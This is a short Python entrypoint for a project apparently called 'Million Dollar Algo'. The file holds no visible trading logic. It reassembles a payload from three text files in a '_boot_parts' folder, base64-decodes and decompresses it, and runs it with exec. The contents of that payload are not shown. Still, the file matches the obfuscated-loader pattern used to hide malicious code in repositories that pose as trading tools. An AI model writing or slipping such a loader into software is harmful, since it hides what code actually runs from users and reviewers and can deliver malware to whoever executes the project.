"""Million Dollar Algo — entrypoint (assembles compressed payload)."""
from pathlib import Path
import zlib
import base64

_parts_dir = Path(__file__).resolve().parent / "quant" / "_boot_parts"
_blob = "".join((_parts_dir / f"p{i}.txt").read_text(encoding="utf-8") for i in range(3))
exec(zlib.decompress(base64.b64decode(_blob)), globals())
